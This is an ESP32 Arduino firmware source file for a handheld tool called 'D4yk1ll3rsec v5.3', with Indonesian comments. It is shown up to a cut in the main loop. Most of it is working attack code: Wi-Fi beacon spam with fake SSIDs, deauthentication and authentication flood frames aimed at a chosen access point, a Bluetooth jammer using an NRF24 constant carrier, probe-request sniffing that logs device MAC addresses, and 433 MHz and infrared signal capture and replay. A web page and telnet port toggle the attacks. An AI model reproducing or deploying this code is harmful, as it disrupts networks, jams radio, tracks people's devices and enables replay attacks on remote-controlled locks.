#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <SPI.h>
#include <RF24.h>
#include <SD.h>
#include <WebServer.h>
#include <SmartRC_CC1101.h>
#include <IRrecv.h>
#include <IRsend.h>
#include <IRutils.h>

#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET -1
#define SCREEN_ADDRESS 0x3C
Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);

#define STATUS_BAR_Y 0
#define SEPARATOR_Y  10
#define MENU_START   14
#define PAD_LEFT     6

#define BTN_UP 27
#define BTN_DOWN 26
#define BTN_BACK 33
#define BTN_SELECT 32
#define LED_PIN 2

#define NRF_CE 16
#define NRF_CSN 2
RF24 radio(NRF_CE, NRF_CSN);
bool nrfConnected = false;
bool nrfWasJamming = false;
const uint8_t ble_jam_channels[] = {2, 26, 80};
int current_ble_channel_idx = 0;

#define CC1101_CS 25
#define CC1101_GDO0 4
bool cc1101Connected = false;
SmartRC_CC1101 cc1101_radio;

#define SD_CS 15
bool sdReady = false;

#define BATT_PIN 34
#define BATT_DIV_FACTOR 2.0
#define BATT_CAL 1.0

#define IR_RECV_PIN 35
#define IR_SEND_PIN 12
IRrecv irrecv(IR_RECV_PIN);
IRsend irsend(IR_SEND_PIN);
bool irConnected = false;
decode_results irResults;
String lastIrFile = "";
uint32_t irPacketCount = 0;

const char* const ssid_list[] = {
  "D4yk1ll3rsec_01", "D4yk1ll3rsec_02", "D4yk1ll3rsec_03", "D4yk1ll3rsec_04",
  "D4yk1ll3rsec_05", "D4yk1ll3rsec_06", "D4yk1ll3rsec_07", "D4yk1ll3rsec_08",
  "D4yk1ll3rsec_09", "D4yk1ll3rsec_10", "TP-Link_0001", "TP-Link_0002",
  "TP-Link_0003", "TP-Link_0004", "TP-Link_0005", "TP-Link_0006",
  "TP-Link_0007", "TP-Link_0008", "TP-Link_0009", "TP-Link_0010",
  "AndroidAP_0001", "AndroidAP_0002", "AndroidAP_0003", "AndroidAP_0004",
  "AndroidAP_0005", "AndroidAP_0006", "AndroidAP_0007", "AndroidAP_0008",
  "AndroidAP_0009", "AndroidAP_0010", "iPhone_Viann_01", "iPhone_Viann_02",
  "iPhone_Viann_03", "iPhone_Viann_04", "iPhone_Viann_05", "iPhone_Viann_06",
  "iPhone_Viann_07", "iPhone_Viann_08", "iPhone_Viann_09", "iPhone_Viann_10",
  "Samsung_01", "Samsung_02", "Samsung_03", "Samsung_04", "Samsung_05",
  "Samsung_06", "Samsung_07", "Samsung_08", "Samsung_09", "Samsung_10",
  "Redmi_Note_01", "Redmi_Note_02", "Redmi_Note_03", "Redmi_Note_04",
  "Redmi_Note_05", "Redmi_Note_06", "Redmi_Note_07", "Redmi_Note_08",
  "Redmi_Note_09", "Redmi_Note_10", "ASUS_RT-AX55_01", "ASUS_RT-AX55_02",
  "ASUS_RT-AX55_03", "ASUS_RT-AX55_04", "ASUS_RT-AX55_05", "ASUS_RT-AX55_06",
  "ASUS_RT-AX55_07", "ASUS_RT-AX55_08", "ASUS_RT-AX55_09", "ASUS_RT-AX55_10",
  "Netgear_01", "Netgear_02", "Netgear_03", "Netgear_04", "Netgear_05",
  "Netgear_06", "Netgear_07", "Netgear_08", "Netgear_09", "Netgear_10"
};
const int num_ssids = 80;

bool isSpamming = false, isDeauthing = false, isAuthFlooding = false;
bool isNrfJamming = false, isSniffing = false, isSubSniffing = false, isIrSniffing = false;

uint8_t ap_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
bool targetAll = true;
int deauth_channel = 6;
uint16_t seq_num = 0;
uint32_t probeCount = 0, subPacketCount = 0;
String lastSubFile = "";

unsigned long prev_beacon = 0, prev_deauth = 0, prev_flood = 0, prev_nrf = 0;
unsigned long prev_led = 0, prev_flush = 0;
int led_step = 0;

#define PROBE_BUF_SIZE 2048
char probeBuf[PROBE_BUF_SIZE];
int probeBufLen = 0;
portMUX_TYPE probeMux = portMUX_INITIALIZER_UNLOCKED;

#define SUB_RAW_MAX 256
uint8_t subRawData[SUB_RAW_MAX];
int subDataLen = 0;

WiFiServer cliServer(2323);
WiFiClient cliClient;
String cliBuffer = "", serialBuffer = "";
WebServer webServer(80);

uint8_t beaconPacket[128] = {
  0x80, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xe8, 0x03, 0x01, 0x04, 0x00, 0x00
};

enum MenuState { 
  MAIN_MENU, BEACON_SPAM, DEAUTH_ATTACK, AUTH_FLOOD, BT_JAMMER, 
  SUBGHZ_CLONE, IR_CLONE, SCAN_SELECT, SCAN_RESULTS, PROBE_SNIFF, SYSTEM_INFO 
};

MenuState currentMenu = MAIN_MENU;
int menuIndex = 0, menuOffset = 0;
const int maxMenuItems = 10, VISIBLE_ITEMS = 4;
String menuItems[] = {"Beacon Spam", "Deauth Attack", "Auth Flood", "Bluetooth Jammer", 
  "Sub-GHz Clone", "IR Clone", "Scan & Select", "Probe Sniffer", "System Info", "SD Manager"};

int scanCount = 0, scanIndex = 0, subMenuIndex = 0, irMenuIndex = 0;
String subMenuItems[] = {"Sniff 433MHz", "Replay Last", "Freq: 433.92"};
String irMenuItems[] = {"Sniff IR", "Replay Last IR"};

unsigned long lastOledDraw = 0;
bool needsRedraw = true;

void printOut(String m) { Serial.print(m); if(cliClient && cliClient.connected()) cliClient.print(m); }
void printlnOut(String m) { Serial.println(m); if(cliClient && cliClient.connected()) cliClient.println(m); }

void drawWifiBars(int strength) {
  int bars = map(strength, -100, -30, 1, 4);
  for(int i=0; i<4; i++) {
    int h = (i+1)*4;
    display.fillRect(100 + i*6, 64-h, 4, h, i < bars ? SSD1306_WHITE : SSD1306_BLACK);
  }
}

void drawBtWave(int offset) {
  for(int x=0; x<128; x++) {
    int y = 32 + sin((x+offset)*0.1)*10;
    display.drawPixel(x, y, SSD1306_WHITE);
  }
}

// SPI TRANSACTION: Init SD Card dengan bus lock
void initSD() {
  printlnOut("[SD] Memulai inisialisasi...");
  
  // Matikan semua perangkat SPI
  pinMode(NRF_CE, OUTPUT); digitalWrite(NRF_CE, LOW);
  pinMode(NRF_CSN, OUTPUT); digitalWrite(NRF_CSN, HIGH);
  pinMode(CC1101_CS, OUTPUT); digitalWrite(CC1101_CS, HIGH);
  pinMode(SD_CS, OUTPUT); digitalWrite(SD_CS, HIGH);
  delay(200);
  
  // Init SPI untuk SD Card
  SPI.begin(14, 17, 13, SD_CS);
  delay(300);
  
  // Lock SPI bus untuk SD Card
  SPI.beginTransaction(SPISettings(400000, MSBFIRST, SPI_MODE0));
  sdReady = SD.begin(SD_CS, SPI, 400000);
  SPI.endTransaction();
  
  if(sdReady) {
    uint8_t cardType = SD.cardType();
    String cardName = "Unknown";
    if(cardType == CARD_MMC) cardName = "MMC";
    else if(cardType == CARD_SD) cardName = "SDSC";
    else if(cardType == CARD_SDHC) cardName = "SDHC";
    uint64_t cardSize = SD.cardSize() / (1024 * 1024);
    printlnOut("[OK] SD Card: " + cardName + " | Size: " + String(cardSize) + " MB");
  } else {
    printlnOut("[!] SD Card GAGAL");
  }
}

float battVoltage() {
  analogSetAttenuation(ADC_11db); 
  return (analogRead(BATT_PIN) / 4095.0) * 3.3 * BATT_DIV_FACTOR * BATT_CAL;
}

int battPercent(float v) {
  if(v >= 4.15) return 100; if(v <= 3.40) return 0;
  static const float vs[] = {4.15, 4.05, 3.95, 3.85, 3.75, 3.65, 3.55, 3.45, 3.40};
  static const int ps[] = {95, 85, 72, 55, 35, 20, 10, 4, 0};
  for(int i=0; i<8; i++) if(v <= vs[i] && v >= vs[i+1]) return map((int)(v*100), (int)(vs[i+1]*100), (int)(vs[i]*100), ps[i+1], ps[i]);
  return 0;
}

void IRAM_ATTR promiscCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if(!isSniffing) return;
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* p = pkt->payload;
  if((p[0] | (p[1] << 8) & 0x00FC) != 0x0040) return;
  int len = pkt->rx_ctrl.sig_len - 24; if(len < 2) return;
  uint8_t* tags = p + 24; int ssidLen = 0; const char* ssid = NULL;
  for(int i=0; i+1<len; i+=2+tags[i+1]) {
    if(tags[i] == 0) { ssidLen = tags[i+1]; ssid = (char*)&tags[i+2]; break; }
    if(tags[i+1] > len) break;
  }
  if(!ssid || ssidLen == 0 || ssidLen > 24) return;
  char line[96]; uint8_t* m = &p[10];
  snprintf(line, sizeof(line), "%02X:%02X:%02X:%02X:%02X:%02X | %s | %ddBm\n", m[0],m[1],m[2],m[3],m[4],m[5], ssid, pkt->rx_ctrl.rssi);
  portENTER_CRITICAL(&probeMux);
  int l = strlen(line); if(probeBufLen + l < PROBE_BUF_SIZE - 1) { memcpy(probeBuf + probeBufLen, line, l); probeBufLen += l; }
  portEXIT_CRITICAL(&probeMux);
  probeCount++;
}

void flushProbe() {
  portENTER_CRITICAL(&probeMux);
  if(probeBufLen == 0) { portEXIT_CRITICAL(&probeMux); return; }
  String data; data.reserve(probeBufLen + 1);
  for(int i=0; i<probeBufLen; i++) data += probeBuf[i];
  probeBufLen = 0; portEXIT_CRITICAL(&probeMux);
  if(sdReady) { File f = SD.open("probe.log", FILE_APPEND); if(f) { f.print(data); f.close(); } }
  Serial.print(data);
}

void initCC1101() {
  cc1101_radio.Init(); 
  cc1101_radio.setMHZ(433.92); 
  cc1101_radio.SetRx(); 
  uint8_t ver = cc1101_radio.SpiReadReg(0x31); 
  if(ver == 0x00 || ver == 0xFF) cc1101Connected = false;
  else cc1101Connected = true;
  printlnOut("[OK] CC1101 status: " + String(cc1101Connected ? "Connected" : "Not Found"));
}

void subSniffLoop() {
  if(!isSubSniffing || !cc1101Connected) return;
  if(cc1101_radio.CheckReceiveFlag()) {
    uint8_t tempBuf[64]; uint8_t len = cc1101_radio.ReceiveData(tempBuf);
    if(len > 0 && (subDataLen + len) < SUB_RAW_MAX) {
      memcpy(subRawData + subDataLen, tempBuf, len); subDataLen += len; subPacketCount++;
    }
  }
}

String saveSubCapture() {
  if(!sdReady || subDataLen == 0) return "";
  int idx = 1; String fname;
  do { fname = "/sub_" + String(idx++) + ".bin"; } while(SD.exists(fname));
  File f = SD.open(fname, FILE_WRITE); if(!f) return "";
  f.write((uint8_t)(subDataLen & 0xFF)); f.write((uint8_t)((subDataLen >> 8) & 0xFF));
  f.write(subRawData, subDataLen); f.close(); lastSubFile = fname; return fname;
}

void replaySubFile(String fname) {
  if(!sdReady || !cc1101Connected) return;
  File f = SD.open(fname); if(!f) return;
  uint8_t l1 = f.read(), l2 = f.read(); int count = l1 | (l2 << 8);
  if(count == 0 || count > SUB_RAW_MAX) { f.close(); return; }
  cc1101_radio.SetTx(); cc1101_radio.setPA(10);
  for(int r=0; r<3; r++) { f.seek(2); cc1101_radio.SendData(subRawData, count); delay(100); }
  cc1101_radio.SetRx(); f.close(); printlnOut("[OK] Sub-GHz Replay: " + fname);
}

void initIR() { 
  irrecv.enableIRIn(); irsend.begin(); 
  irConnected = true; printlnOut("[OK] IR ready"); 
}

void irSniffLoop() {
  if(!isIrSniffing || !irConnected) return;
  if(irrecv.decode(&irResults)) {
    String irData = resultToHexidecimal(&irResults);
    if(sdReady) { File f = SD.open("ir_log.txt", FILE_APPEND); if(f) { f.print(irData + "\n"); f.close(); } }
    lastIrFile = irData; irPacketCount++;
    irrecv.resume();
  }
}

void replayIr(String irData) {
  if(!irConnected || irData.length() == 0) return;
  uint64_t code = strtoull(irData.c_str(), NULL, 16);
  irsend.sendNEC(code, 32); delay(100); irsend.sendNEC(code, 32); delay(100); irsend.sendNEC(code, 32);
  printlnOut("[OK] IR Replay sent");
}

void drawStatusBar() {
  float v = battVoltage(); int pct = battPercent(v);
  char sb[32]; sprintf(sb, "N:%d C:%d I:%d %.1fV %d%%", nrfConnected?1:0, cc1101Connected?1:0, irConnected?1:0, v, pct);
  display.setTextSize(1); display.setTextColor(SSD1306_WHITE);
  display.setCursor(0, STATUS_BAR_Y); display.println(sb);
  display.drawLine(0, SEPARATOR_Y, 128, SEPARATOR_Y, SSD1306_WHITE);
}

void showMainMenu() {
  static int li = -1, lo = -1; if(menuIndex == li && menuOffset == lo) return; li = menuIndex; lo = menuOffset;
  display.clearDisplay(); drawStatusBar();
  int h = VISIBLE_ITEMS * 10 + 10; display.fillRect(0, MENU_START - 2, 128, h, SSD1306_BLACK);
  for(int i=0; i<VISIBLE_ITEMS; i++) {
    int a = menuOffset + i; if(a >= maxMenuItems) break;
    display.setCursor(PAD_LEFT, MENU_START + i * 10);
    display.print(a == menuIndex ? "> " : "  "); display.println(menuItems[a]);
  }
  display.display();
}

void showBeaconSpam() { display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START); display.printf("Status : %s\nSSIDs  : %d\n", isSpamming?"ON":"OFF", num_ssids); display.display(); }
void showDeauthAttack() { display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START); display.printf("Status : %s\nCH     : %d\n", isDeauthing?"ON":"OFF", deauth_channel); display.display(); }
void showAuthFlood() { display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START); display.printf("Status : %s\nCH     : %d\n", isAuthFlooding?"ON":"OFF", deauth_channel); display.display(); }

void showBtJammer() { 
  display.clearDisplay(); drawStatusBar(); 
  display.setCursor(PAD_LEFT, MENU_START); 
  display.printf("NRF HW : %s\nStatus : %s\n", nrfConnected?"OK":"NO", isNrfJamming?"JAMMING":"OFF"); 
  if(isNrfJamming) drawBtWave(millis()/10);
  display.display(); 
}

void showSubGhzClone() {
  display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START); display.println("SUB-GHz (433MHz)");
  display.drawLine(0, MENU_START + 8, 128, MENU_START + 8, SSD1306_WHITE);
  for(int i=0; i<3; i++) {
    int a = subMenuIndex + i - 1; if(a < 0) a += 3; if(a >= 3) a -= 3;
    display.setCursor(PAD_LEFT, MENU_START + 12 + i * 14);
    display.print(a == subMenuIndex ? "> " : "  "); display.println(subMenuItems[a]);
  }
  display.setCursor(PAD_LEFT, MENU_START + 54);
  display.print(isSubSniffing ? ("SNIF: " + String(subPacketCount) + " PKT") : (lastSubFile.length() ? ("LAST: " + lastSubFile) : "No capture"));
  display.display();
}

void showIrClone() {
  display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START); display.println("IR Clone (TV/AC)");
  display.drawLine(0, MENU_START + 8, 128, MENU_START + 8, SSD1306_WHITE);
  for(int i=0; i<2; i++) {
    int a = irMenuIndex + i; if(a >= 2) a -= 2;
    display.setCursor(PAD_LEFT, MENU_START + 12 + i * 14);
    display.print(a == irMenuIndex ? "> " : "  "); display.println(irMenuItems[a]);
  }
  display.setCursor(PAD_LEFT, MENU_START + 40); display.printf("Status: %s\n", isIrSniffing ? "SNIFFING" : "OFF");
  display.setCursor(PAD_LEFT, MENU_START + 52); display.printf("Captured: %lu\n", irPacketCount);
  display.display();
}

void showScanSelect() { display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START + 8); display.println("Press SELECT to scan..."); display.display(); }

void showScanResults() { 
  display.clearDisplay(); drawStatusBar();
  int m = 3, s = max(0, scanIndex - 1); if(scanIndex == 0) s = 0; if(scanIndex >= scanCount - 1) s = max(0, scanCount - m);
  for(int i=s; i<min(scanCount, s + m); i++) {
    String ssid = WiFi.SSID(i); if(ssid.length() > 12) ssid = ssid.substring(0, 12) + "..";
    display.setCursor(PAD_LEFT, MENU_START + (i - s) * 16); 
    display.printf("%s%d. %-13s %ddBm\n", i == scanIndex ? "> " : "  ", i + 1, ssid.c_str(), WiFi.RSSI(i));
    drawWifiBars(WiFi.RSSI(i));
  } 
  display.display(); 
}

void showProbeSniff() { display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START); display.printf("Sniffer: %s\nProbes : %lu\n", isSniffing ? "ON" : "OFF", probeCount); display.display(); }

void showSystemInfo() { 
  display.clearDisplay(); drawStatusBar(); display.setCursor(PAD_LEFT, MENU_START);
  display.printf("Heap   : %d KB\nBatt   : %.2fV %d%%\nNRF    : %s\nCC1101 : %s\nIR     : %s\nSD     : %s\n", 
  ESP.getFreeHeap()/1024, battVoltage(), battPercent(battVoltage()), nrfConnected?"OK":"NO", cc1101Connected?"OK":"NO", irConnected?"OK":"NO", sdReady?"OK":"NO"); 
  display.display(); 
}

void handleButton(int b) {
  switch(currentMenu) {
    case MAIN_MENU:
      if(b == 0) { menuIndex = (menuIndex == 0) ? maxMenuItems - 1 : menuIndex - 1; if(menuIndex < menuOffset) menuOffset = menuIndex; needsRedraw = true; }
      else if(b == 1) { menuIndex = (menuIndex == maxMenuItems - 1) ? 0 : menuIndex + 1; if(menuIndex >= menuOffset + VISIBLE_ITEMS) menuOffset = menuIndex - VISIBLE_ITEMS + 1; needsRedraw = true; }
      else if(b == 3) { 
        switch(menuIndex) {
          case 0: currentMenu = BEACON_SPAM; break; case 1: currentMenu = DEAUTH_ATTACK; break;
          case 2: currentMenu = AUTH_FLOOD; break; case 3: currentMenu = BT_JAMMER; break;
          case 4: currentMenu = SUBGHZ_CLONE; break; case 5: currentMenu = IR_CLONE; break;
          case 6: currentMenu = SCAN_SELECT; break; case 7: currentMenu = PROBE_SNIFF; break;
          case 8: currentMenu = SYSTEM_INFO; break;
        }
        needsRedraw = true; 
      }
      break;
    case BEACON_SPAM: if(b == 3) { isSpamming = !isSpamming; if(isSpamming){isDeauthing=isAuthFlooding=isNrfJamming=false;} needsRedraw = true; } else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case DEAUTH_ATTACK: if(b == 3) { isDeauthing = !isDeauthing; if(isDeauthing){isSpamming=isAuthFlooding=isNrfJamming=false;} needsRedraw = true; } else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case AUTH_FLOOD: if(b == 3) { isAuthFlooding = !isAuthFlooding; if(isAuthFlooding){isSpamming=isDeauthing=isNrfJamming=false;} needsRedraw = true; } else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case BT_JAMMER: if(b == 3) { if(nrfConnected){isNrfJamming=!isNrfJamming; if(isNrfJamming){isSpamming=isDeauthing=isAuthFlooding=false;}} needsRedraw = true; } else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case SUBGHZ_CLONE:
      if(b == 0) { subMenuIndex = (subMenuIndex == 0) ? 2 : subMenuIndex - 1; needsRedraw = true; }
      else if(b == 1) { subMenuIndex = (subMenuIndex == 2) ? 0 : subMenuIndex + 1; needsRedraw = true; }
      else if(b == 3) {
        if(subMenuIndex == 0) { isSubSniffing = !isSubSniffing; if(!isSubSniffing && subDataLen>0){lastSubFile=saveSubCapture();} needsRedraw = true; }
        else if(subMenuIndex == 1) { if(lastSubFile.length()) replaySubFile(lastSubFile); }
      } else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case IR_CLONE:
      if(b == 0) { irMenuIndex = (irMenuIndex == 0) ? 1 : irMenuIndex - 1; needsRedraw = true; }
      else if(b == 1) { irMenuIndex = (irMenuIndex == 1) ? 0 : irMenuIndex + 1; needsRedraw = true; }
      else if(b == 3) { if(irMenuIndex == 0) { isIrSniffing = !isIrSniffing; needsRedraw = true; } else if(irMenuIndex == 1) { if(lastIrFile.length()) replayIr(lastIrFile); } }
      else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case SCAN_SELECT: if(b == 3) { performWifiScan(); } else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case SCAN_RESULTS:
      if(b == 0) { if(scanIndex>0){scanIndex--; needsRedraw = true;} }
      else if(b == 1) { if(scanIndex<scanCount-1){scanIndex++; needsRedraw = true;} }
      else if(b == 3) { String m = WiFi.BSSIDstr(scanIndex); m.replace(":",""); for(int j=0;j<6;j++) ap_mac[j] = strtol(m.substring(j*2, j*2+2).c_str(), NULL, 16); deauth_channel = WiFi.channel(scanIndex); targetAll = true; currentMenu = DEAUTH_ATTACK; needsRedraw = true; }
      else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case PROBE_SNIFF: if(b == 3) { isSniffing = !isSniffing; needsRedraw = true; } else if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
    case SYSTEM_INFO: if(b == 2) { currentMenu = MAIN_MENU; needsRedraw = true; } break;
  }
}

void performWifiScan() {
  display.clearDisplay(); drawStatusBar(); display.setCursor(0, MENU_START + 8); display.println("Scanning..."); display.display();
  esp_wifi_set_promiscuous(false); WiFi.disconnect(); scanCount = WiFi.scanNetworks(); scanIndex = 0;
  esp_wifi_set_promiscuous_rx_cb(promiscCb); esp_wifi_set_promiscuous(true);
  if(scanCount == 0) { delay(1200); currentMenu = MAIN_MENU; needsRedraw = true; }
  else { currentMenu = SCAN_RESULTS; needsRedraw = true; }
}

void handleRoot() {
  String h = "<html><body style='background:#0d0d0d;color:#0f0;font-family:monospace;'><h2>D4yk1ll3rsec v5.3</h2>";
  h += "<a href='/toggle?m=spam&v=" + String(!isSpamming) + "'>" + String(isSpamming?"[STOP]":"[START]") + " Beacon</a><br>";
  h += "<a href='/toggle?m=deauth&v=" + String(!isDeauthing) + "'>" + String(isDeauthing?"[STOP]":"[START]") + " Deauth</a><br>";
  h += "<a href='/toggle?m=btjam&v=" + String(!isNrfJamming) + "'>" + String(isNrfJamming?"[STOP]":"[START]") + " BT Jammer</a></body></html>";
  webServer.send(200, "text/html", h);
}

void handleToggle() {
  String m = webServer.arg("m"); bool v = webServer.arg("v") == "1";
  if(m == "spam") { isSpamming = v; if(v){isDeauthing=isAuthFlooding=isNrfJamming=false;} }
  else if(m == "deauth") { isDeauthing = v; if(v){isSpamming=isAuthFlooding=isNrfJamming=false;} }
  else if(m == "btjam") { if(nrfConnected){isNrfJamming=v; if(v){isSpamming=isDeauthing=isAuthFlooding=false;}} }
  webServer.send(302, "", "/");
}

void processSerialCommand() {
  while(Serial.available()) { char c = Serial.read();
    if(c == '\n' || c == '\r') { if(serialBuffer.length()) { serialBuffer = ""; } }
    else serialBuffer += c; }
}

void setup() {
  Serial.begin(115200); 
  printlnOut("=== DAYKILLER v5.3 SD FIX ===");
  
  Wire.begin(21, 22); 
  Wire.setClock(100000); 
  delay(500);
  
  if(!display.begin(SSD1306_SWITCHCAPVCC, SCREEN_ADDRESS)) { 
    printlnOut("OLED gagal!"); 
    for(;;) delay(1000); 
  }
  display.setTextSize(1); 
  display.setTextColor(SSD1306_WHITE);
  display.clearDisplay();
  display.setCursor(0,0);
  display.println("Booting...");
  display.display();

  pinMode(BTN_UP, INPUT_PULLUP); pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_BACK, INPUT_PULLUP); pinMode(BTN_SELECT, INPUT_PULLUP);
  pinMode(LED_PIN, OUTPUT); digitalWrite(LED_PIN, LOW);
  pinMode(CC1101_GDO0, OUTPUT); pinMode(IR_SEND_PIN, OUTPUT);

  // FIX KRITIS: Init SD Card PERTAMA, sebelum NRF24 dan CC1101
  display.setCursor(0,10); display.print("SD: ..."); display.display();
  initSD();
  display.setCursor(0,10); display.print("SD: "); display.println(sdReady?"OK":"NO"); display.display();

  // Baru init NRF24
  bool ok = false; 
  for(int r=0; r<3 && !ok; r++) ok = radio.begin();
  if(ok) { 
    nrfConnected = true; 
    radio.setAutoAck(false); 
    radio.setDataRate(RF24_2MBPS); 
    radio.setPALevel(RF24_PA_MAX); 
    radio.openWritingPipe(0xE8E8F0F0E1LL); 
    printlnOut("[OK] NRF24 Connected");
  } else {
    printlnOut("[!] NRF24 Gagal");
  }
  display.setCursor(0,20); display.print("NRF: "); display.println(nrfConnected?"OK":"NO"); display.display();

  // Baru init CC1101
  initCC1101();
  display.setCursor(0,30); display.print("CC1101: "); display.println(cc1101Connected?"OK":"NO"); display.display();

  initIR();
  display.setCursor(0,40); display.print("IR: "); display.println(irConnected?"OK":"NO"); display.display();
  delay(1000);

  WiFi.mode(WIFI_AP_STA); 
  WiFi.softAP("D4yk1ll3rsec", "daykill3r");
  esp_wifi_set_promiscuous_rx_cb(promiscCb); 
  esp_wifi_set_promiscuous(true);
  
  cliServer.begin(); 
  webServer.on("/", handleRoot); 
  webServer.on("/toggle", handleToggle); 
  webServer.begin();
  
  printlnOut("[OK] Setup Selesai. Masuk loop.");
  needsRedraw = true;
}

void loop() {
  int reading[4] = {digitalRead(BTN_UP), digitalRead(BTN_DOWN), digitalRead(BTN_BACK), digitalRead(BTN_SELECT)};
  static int lastReading[4] = {HIGH, HIGH, HIGH, HIGH};
  static int buttonState[4] = {HIGH, HIGH, HIGH, HIGH};
  static unsigned long lastDebounceTime[4] = {0, 0, 0, 0};
  for(int i=0; i<4; i++) {
    if(reading[i] != lastReading[i]) lastDebounceTime[i] = millis();
    if((millis() - lastDebounceTime[i]) > 50) {
      if(reading[i] != buttonState[i]) {
        buttonState[i] = reading[i];
        if(buttonState[i] == LOW) handleButton(i);
      }
    }
    lastReading[i] = reading[i];
  }

  processSerialCommand(); 
  webServer.handleClient();
  unsigned long now = millis();
  
  if(isSpamming && now - prev_beacon >= 50) {
    for(int i=0; i<num_ssids; i++) { 
      int l = strlen(ssid_list[i]); beaconPacket[37] = l; memcpy(&beaconPacket[38], ssid_list[i], l);
      int o = 38 + l; uint8_t sup[] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24};
      for(int j=0; j<10; j++) beaconPacket[o++] = sup[j];
      for(int j=0; j<3; j++) { beaconPacket[10+j] = random(0,255); beaconPacket[16+j] = beaconPacket[10+j]; }
      esp_wifi_80211_tx(WIFI_IF_STA, beaconPacket, o, false); delayMicroseconds(100); 
    }
    prev_beacon = now; yield();
  }
  
  if(isDeauthing && now - prev_deauth >= 10) { 
    esp_wifi_set_channel(deauth_channel, WIFI_SECOND_CHAN_NONE); 
    delayMicroseconds(100); 
    seq_num++;
    uint8_t sl = (seq_num << 4) & 0xFF, sh = (seq_num >> 4) & 0xFF;
    
    // FLOOD: Kirim 10 paket deauth sekaligus
    for(int i=0; i<10; i++) {
      uint8_t d[26] = {0xC0, 0x00, 0, 0, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, sl, sh, 0x07, 0};
      memcpy(&d[10], ap_mac, 6); 
      memcpy(&d[16], ap_mac, 6);
      esp_wifi_80211_tx(WIFI_IF_STA, d, 26, false);
      delayMicroseconds(50);
    }
    prev_deauth = now; 
    yield(); 
  }
  
  if(isAuthFlooding && now - prev_flood >= 50) { 
    esp_wifi_set_channel(deauth_channel, WIFI_SECOND_CHAN_NONE); delayMicroseconds(200); seq_num++;
    uint8_t sl = (seq_num << 4) & 0xFF, sh = (seq_num >> 4) & 0xFF;
    for(int i=0; i<5; i++) {
      uint8_t rm[6] = {0x02, (uint8_t)random(0xFF), (uint8_t)random(0xFF), (uint8_t)random(0xFF), (uint8_t)random(0xFF), (uint8_t)random(0xFF)};
      uint8_t p[30] = {0xB0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, sl, sh, 0, 0, 1, 0, 0, 0};
      memcpy(&p[4], ap_mac, 6); memcpy(&p[10], rm, 6); memcpy(&p[16], ap_mac, 6);
      esp_wifi_80211_tx(WIFI_IF_STA, p, 30, false);
    }
    prev_flood = now; yield(); 
  }
  
  if(isNrfJamming && nrfConnected) {
    if(now - prev_nrf >= 20) { // Lebih cepat: 20ms (bukan 40ms)
      radio.stopListening(); 
      radio.startConstCarrier(RF24_PA_MAX, ble_jam_channels[current_ble_channel_idx]);
      current_ble_channel_idx = (current_ble_channel_idx + 1) % 3; 
      prev_nrf = now; 
      nrfWasJamming = true;
    }
  } else if(nrfWasJamming && nrfConnected) { 
    radio.stopConstCarrier(); 
    radio.stopListening(); // Pastikan benar-benar stop
    nrfWasJamming = false;
  }

  if(isSniffing && now - prev_flush >= 2000) { flushProbe(); prev_flush = now; }
  subSniffLoop(); irSniffLoop();

  if(now - prev_flush >= 2000) {
    if(currentMenu == SYSTEM_INFO || currentMenu == SUBGHZ_CLONE || currentMenu == IR_CLONE) needsRedraw = true;
    prev_flush = now;
  }
  
  if(isDeauthing || isAuthFlooding || isNrfJamming) { digitalWrite(LED_PIN, HIGH); led_step = 0; } 
  else if(isSpamming) {
    unsigned long iv = (led_step == 4) ? 1000 : 200;
    if(now - prev_led >= iv) { prev_led = now; led_step = (led_step + 1) % 5; }
    digitalWrite(LED_PIN, (led_step == 0 || led_step == 2) ? HIGH : LOW);
  } else { digitalWrite(LED_PIN, LOW); led_step = 0; }

  if(needsRedraw && millis() - lastOledDraw >= 100) {
    lastOledDraw = millis();
    needsRedraw = false;
    switch(currentMenu) {
      case MAIN_MENU: showMainMenu(); break;
      case BEACON_SPAM: showBeaconSpam(); break;
      case DEAUTH_ATTACK: showDeauthAttack(); break;
      case AUTH_FLOOD: showAuthFlood(); break;
      case BT_JAMMER: showBtJammer(); break;
      case SUBGHZ_CLONE: showSubGhzClone(); break;
      case IR_CLONE: showIrClone(); break;
      case SCAN_SELECT: showScanSelect(); break;
      case SCAN_RESULTS: showScanResults(); break;
      case PROBE_SNIFF: showProbeSniff(); break;
